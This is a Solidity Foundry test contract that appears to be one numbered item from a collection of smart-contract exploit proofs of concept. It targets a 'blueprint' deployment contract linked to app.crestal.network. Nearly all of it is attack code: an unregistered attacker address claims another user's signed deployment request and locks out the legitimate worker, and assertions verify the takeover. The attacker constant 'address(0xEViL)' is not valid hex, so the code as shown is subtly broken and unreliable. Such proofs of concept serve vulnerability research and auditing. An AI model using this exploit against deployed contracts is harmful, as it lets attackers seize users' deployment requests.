// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L04_r1 is ExhibitHarness {
    address internal constant RELAYER = address(0x1234);
    address internal constant ATTACKER = address(0xEViL);

    string internal constant PROPOSAL = "cHJvcG9zYWw=";
    string internal constant URL = "app.crestal.network";

    function _createWithSig(bytes32 pid) internal returns (bytes32 reqId) {
        (bytes memory sig,) = generateSignature(pid, PROPOSAL, URL);
        vm.prank(RELAYER);
        reqId = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, PROPOSAL, URL, sig);
    }

    function _claim(bytes32 pid, bytes32 reqId, address who) internal returns (bool ok) {
        vm.prank(who);
        (ok,) = address(blueprint).call(
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid, reqId))
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // legitimate worker registers a public key
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey("0xdeadbeef");

        // user signs request #1; relayer submits via the WithSig path
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createWithSig(pid1);

        // probe BEFORE: legitimate worker claims a fresh deployment request
        vm.prank(workerAddress);
        (bool okBefore,) = _probe("workerClaimsRequest", address(blueprint), abi.encodeCall(
            blueprint.submitDeploymentRequest, (pid1, req1)
        ));
        assertTrue(okBefore, "worker could not claim before attack");

        // user signs request #2 (fresh project); relayer submits
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createWithSig(pid2);

        // ATTACK: unregistered attacker claims the deployment request
        vm.prank(ATTACKER);
        bytes memory data = abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2));
        bool ok = _bypass("unregisteredWorkerClaimsDeployment", address(blueprint), data);
        assertTrue(ok, "attacker claim failed");

        // attacker is now the assigned worker
        (, address assignedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(assignedWorker, ATTACKER, "attacker not assigned as worker");

        // probe AFTER: legitimate worker tries to claim the fresh request -> reverts
        vm.prank(workerAddress);
        (bool okAfter,) = _probe("workerClaimsRequest", address(blueprint), abi.encodeCall(
            blueprint.submitDeploymentRequest, (pid2, req2)
        ));
        assertFalse(okAfter, "worker claim should be blocked after attack");
    }
}
